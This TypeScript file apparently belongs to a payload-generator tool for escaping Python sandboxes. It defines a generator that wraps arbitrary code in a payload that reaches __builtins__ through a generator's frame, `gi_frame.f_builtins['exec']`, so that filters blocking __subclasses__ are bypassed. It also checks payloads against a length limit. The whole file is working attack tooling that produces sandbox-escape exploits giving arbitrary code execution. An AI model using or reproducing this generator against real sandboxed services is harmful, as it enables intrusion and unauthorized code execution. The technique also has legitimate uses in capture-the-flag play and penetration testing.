import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';
import { escapePyString } from '../../utils/escapePyString';

/**
 * Recover __builtins__ without __subclasses__ using a generator frame:
 *   (a for a in ()).gi_frame.f_builtins
 *
 * This is useful when __subclasses__ is blocked or filtered.
 * Wraps the user's code in a self-contained generator frame introspection payload.
 * Unlike the subclass chain approach, this doesn't need a fragile index —
 * it uses a self-contained builtins gadget.
 */
export const generatorFrameBuiltinsGenerator: PayloadGenerator = {
  name: 'generatorFrameBuiltins',
  description:
    'Recover __builtins__ via generator frame introspection without touching __subclasses__: '
    + '(a for a in ()).gi_frame.f_builtins. Self-contained — no fragile index needed.',
  category: 'composite',
  generate: (code: string, limitations: LimitationState, _options?: GeneratorOptions): PayloadResult | null => {
    if (!code) return null;

    const escaped = escapePyString(code);
    const payload = `(a for a in ()).gi_frame.f_builtins['exec']('${escaped}')`;

    if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

    return {
      payload,
      technique: 'Generator Frame Builtins',
      category: 'composite',
    };
  },
};
